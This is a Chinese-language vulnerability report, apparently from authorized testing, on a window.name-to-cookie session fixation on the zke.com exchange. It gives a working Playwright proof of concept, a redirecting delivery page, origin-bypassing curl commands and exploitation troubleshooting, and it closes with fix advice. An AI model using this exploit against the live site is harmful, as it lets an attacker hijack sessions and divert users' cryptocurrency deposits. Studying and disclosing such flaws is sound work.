# zke.com window.name → token cookie 会话固定（登录 CSRF / 会话固定 → 充值地址劫持）

## 1. 缺陷点

`www.zke.com` / `m.zke.com` 的 SPA 使用同一份 `chunk-vendors.<hash>.js`（本环境 md5 相同，`db233f02`），全局路由守卫：

```js
beforeEnter: function (t, e, n) {
  window.name && (0, r.TV)("token", window.name);   // r.TV = setCookie
  n();
}
```

即：**任意路由进入时，只要 `window.name` 非空，就直接把它写成 `token` cookie**，无格式校验、无来源校验、无一次性 nonce。

`setCookie` 行为：三段式 hostname 时 `domain = "." + 后两段`（=.zke.com）、`path=/`、`expires` 1 年、无 `Secure` / `HttpOnly` / `SameSite`。所以一枚 cookie 覆盖全部子域。

`window.name` 的特殊性：它在跨源导航后**依然保留**。因此

```
第三方页 → window.name = <验证者 token> → location.replace("https://m.zke.com/en_US/login")
```

落地后 SPA 自己把受害者的 `token` cookie 换成验证者的值。不需要受害者点击、输入，也与受害者此前是否登录无关（会直接覆盖原会话）。

各入口 sink 位置（静态确认）：
- `www.zke.com` / `m.zke.com`：login 路由 `beforeEnter` 命中上述代码 —— **sink 在线**。
- `futures.zke.com`（co-index.8d2dd6b1 / 4f719e71）、`mco.zke.com`（604c6c79）：`/login` 路由**无** `beforeEnter`，不能作为注入落地页，但其 `/fe-ex-api` **接受同一 token**。
- `otc.zke.com`：301 → `www.zke.com/en_US/newOtc`，复用 www sink。

## 2. 影响

- 受害者后续所有操作（充值、下单、绑定提现地址）都在**验证者账户**内执行；
- 受害者把自己的币打进"自己页面上显示的充值地址"，实际进入验证者账户；
- 实证：注入后受害者页面 `POST /fe-ex-api/finance/get_charge_address {"symbol":"BTC"}` 返回的是验证者 A 的地址（本环境 A=1D4SsXHB…、受害 B=18aeWtp…），影响从 profile 回显升级为**资金归属被劫持**；
- 受害者在被固定的会话里绑定提现地址 → 地址归属被导向验证者；
- 受害者原会话被顶掉，可造成"看似登出/异常"的用户感知。

## 3. 复现步骤（Playwright + curl）

```python
# 环境：Linux + Playwright Chromium；验证者 token = TOKEN_A（64 hex）
# 受害者 context 预置自有会话 cookie token=TOKEN_B（可选，两种情形都成立）

ctx = browser.new_context()
# 1) baseline：受害者是 B
ctx.add_cookies([{"name": "token", "value": TOKEN_B,
                  "domain": ".zke.com", "path": "/"}])
page = ctx.new_page()
page.goto("https://m.zke.com/en_US/login")
print(page.evaluate("document.cookie"))          # token=TOKEN_B

def user_info(page, path="/fe-ex-api/common/user_info"):
    tok = [c for c in page.context.cookies() if c["name"] == "token"]
    tok = tok[0]["value"] if tok else ""
    return page.evaluate("""async ([t,p]) => (await fetch(p,
        {method:'POST', headers:{'Content-Type':'application/json','exchange-token':t},
         body:'{}'})).json()""", [tok, path])

assert user_info(page)["data"]["id"] == <VICTIM_UID>          # 35517640

# 2) 验证页：设置 window.name 后跨源跳转
page.goto(f"http://127.0.0.1:18347/a?t={TOKEN_A}")            # 页面见下方 HTML
page.wait_for_url("**/en_US/login")
page.wait_for_timeout(1500)

# 3) 判据
print(page.evaluate("document.cookie"))                       # token=TOKEN_A
info = user_info(page)
assert info["code"] == "0" and info["data"]["id"] == <VALIDATOR_UID>   # 35517755

# 4) 资金归属判据（最强）：充值地址变成了验证者的
addr = page.evaluate("""async (t) => (await fetch('/fe-ex-api/finance/get_charge_address',
    {method:'POST', headers:{'Content-Type':'application/json','exchange-token':t},
     body:JSON.stringify({symbol:'BTC'})})).json()""", TOKEN_A)
# → {"code":"0","data":{"addressStr":"<验证者 A 的 BTC 地址>"}}

# 5) CDP 看 cookie 属性
c = ctx.cookies()
# domain=.zke.com, path=/, secure=False, httpOnly=False, sameSite=None, expires≈+1y
```

投递页 `a.html`：

```html
<script>
var q = new URLSearchParams(location.search);
window.name = q.get('t');
setTimeout(function () { location.replace('https://m.zke.com/en_US/login'); }, 300);
</script>
```

curl 直连源站（保 Host，绕过代理）：

```bash
IP=<源站IP>          # 本环境 13.113.110.183
curl -s --noproxy '*' --resolve m.zke.com:443:$IP \
  -X POST 'https://m.zke.com/fe-ex-api/common/user_info' \
  -H 'Content-Type: application/json' -H "exchange-token: $TOKEN_A" -d '{}'

curl -s --noproxy '*' --resolve m.zke.com:443:$IP \
  -X POST 'https://m.zke.com/fe-ex-api/finance/get_charge_address' \
  -H 'Content-Type: application/json' -H "exchange-token: $TOKEN_A" \
  -d '{"symbol":"BTC"}'
```

## 4. 跨入口 token 互通矩阵（一次固定劫持多入口）

同一枚验证者 token 直接打各子域 `/fe-ex-api`：

| 入口 | 接口 | 结果 |
|---|---|---|
| m.zke.com | common/user_info | code0，id=验证者 |
| www.zke.com | common/user_info | code0，id=验证者 |
| futures.zke.com | common/user_info | code0，id=验证者 |
| mco.zke.com | common/user_info | code0，id=验证者 |
| www/m/futures/mco | finance/get_charge_address {"symbol":"BTC"} | code0，均返回同一验证者地址 |
| 任一 | /fe-co-api/get_user_info?originUid=&companyId= | code0 |

## 5. 判据

| 档位 | 现象 | 结论 |
|---|---|---|
| baseline | 受害者 cookie=TOKEN_B，user_info → code 0 / id=VICTIM，BTC 地址=18aeWtp… | 受害上下文正常 |
| 验证 | 落地后 cookie=TOKEN_A（Domain=.zke.com），user_info → code 0 / id=VALIDATOR，get_charge_address → 验证者地址 1D4SsXHB…，页面自动跳登录后首页 | **成立** |
| 跨入口 | 同一 TOKEN_A 在 www/m/futures/mco 的 user_info 与 get_charge_address 全部 code 0 且主体一致 | 一枚 token 通吃 |
| 阴性对照 | window.name=64 字节随机串 / 已失效旧 token → 无 token cookie，user_info → `{"code":"10002","msg":"Not logged in"}` | 排除普遍放行 |

## 6. 阴性/受阻断路线（重要，别再走）

**跨站 iframe 零交互变体：本环境未生效。**
- `www/m /en_US/login` 响应确实**无** `X-Frame-Options`、**无** `CSP frame-ancestors`，可以嵌入；
- 但在 **Chromium 159** 下，静态 iframe（`<iframe name="<A token>" src="https://m.zke.com/en_US/login">`）实测：帧内 `window.name` 确为 A token，但帧内 `document.cookie` 为空、整个 cookie jar 里没有 token —— **跨站第三方 cookie 写入被浏览器策略阻断**；
- 因此零交互 iframe 变体只记为 *受浏览器策略阻断（inferred）*，**不能**作为利用证据。可用的仍是顶层导航版（`location.replace`）——它需要受害者被导向攻击者页面，不需要点击。

## 7. 失败排查

- **token 已失效**：验证者账号注册后不要再二次登录（重新登录会顶掉旧 token），token 需在 `/fe-ex-api` 上持续 code 0。
- **读得太早**：SPA 路由守卫在首屏渲染后执行，落地后等 1~1.5s 或等 user_info 网络响应。
- **导航方式**：用 `location.replace` 单次跳转；`window.name` 可能被中间页或同源历史覆盖，投递页不要做多次跳转。
- **落错入口**：只有 www/m 的 login 路由带 sink；futures/mco 的 /login 无 beforeEnter，打它们不会写 cookie（但可用于验证 token 互通）。
- **curl 直连**：必须 `--resolve` 保留 Host，否则静态 chunk 与接口可能落到默认站点，拿到错误 hash/404。

## 8. 修复建议

路由守卫不得把 `window.name` 当凭据来源；如需跨域传 token，用一次性、短 TTL、绑定 origin 的非凭据 code（如 OAuth code）并服务端换取；同时把 `token` cookie 设为 `HttpOnly + Secure + SameSite=Lax/Strict`，并在后端对 token 做来源/绑定校验（不要一枚 token 跨全部业务子域无差别放行）。